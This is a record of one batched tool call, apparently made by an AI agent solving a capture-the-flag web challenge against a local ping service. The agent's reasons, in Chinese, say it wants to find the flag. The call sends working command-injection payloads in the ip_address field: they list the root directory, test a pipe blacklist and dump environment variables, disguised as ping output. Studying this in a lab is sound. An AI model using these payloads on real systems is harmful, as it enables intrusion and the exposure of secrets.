# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_params_group":[{"identifier":"ls_root_no_pipe","params":{"form":{"ip_address":"a; echo \"$(ls /) packets transmitted, 1 received, 0% packet loss\""},"method":"POST","timeout":20,"url":"http://127.0.0.1:32954/ping"},"reason":"无管道列根目录，定位 flag 文件","tool_name":"do_http_request"},{"identifier":"test_pipe_filter","params":{"form":{"ip_address":"a; echo \"$(ls /|head -1) packets transmitted, 1 received, 0% packet loss\""},"method":"POST","timeout":20,"url":"http://127.0.0.1:32954/ping"},"reason":"确认管道符 | 是否被应用层黑名单拦截","tool_name":"do_http_request"},{"identifier":"env_first_line","params":{"form":{"ip_address":"a; echo \"$(env) packets transmitted, 1 received, 0% packet loss\""},"method":"POST","timeout":20,"url":"http://127.0.0.1:32954/ping"},"reason":"查看环境变量是否有 flag 或线索","tool_name":"do_http_request"}],"identifier":"bypass_probe_batch"}
```

